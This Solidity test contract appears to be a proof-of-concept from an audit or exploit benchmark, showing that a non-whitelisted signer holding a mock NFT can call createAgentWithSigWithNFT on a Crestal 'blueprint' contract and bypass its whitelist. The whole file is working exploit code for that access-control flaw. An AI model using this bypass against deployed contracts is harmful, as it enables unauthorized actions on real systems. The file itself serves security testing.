// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_485_L01_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));

        uint256 pk = 0xA11CE;
        address signer = vm.addr(pk);
        nft.mint(signer, 1);

        assertFalse(blueprint.isWhitelistUser(signer), "signer unexpectedly whitelisted");

        bytes32 pid = keccak256("bypass-project");
        string memory proposal = "base64Proposal";
        string memory serverURL = "app.crestal.network";

        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, proposal, serverURL);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        bytes memory data = abi.encodeCall(
            BlueprintCore.createAgentWithSigWithNFT,
            (pid, proposal, address(0), serverURL, sig, 1)
        );

        bool ok = _bypass("nonWhitelistedSignedNFTCreateAgent", address(blueprint), data);
        assertTrue(ok, "signed NFT path did not bypass whitelist");

        assertEq(uint256(blueprint.nftTokenIdMap(1)), uint256(BlueprintCore.Status.Pickup), "NFT not marked used");
    }
}
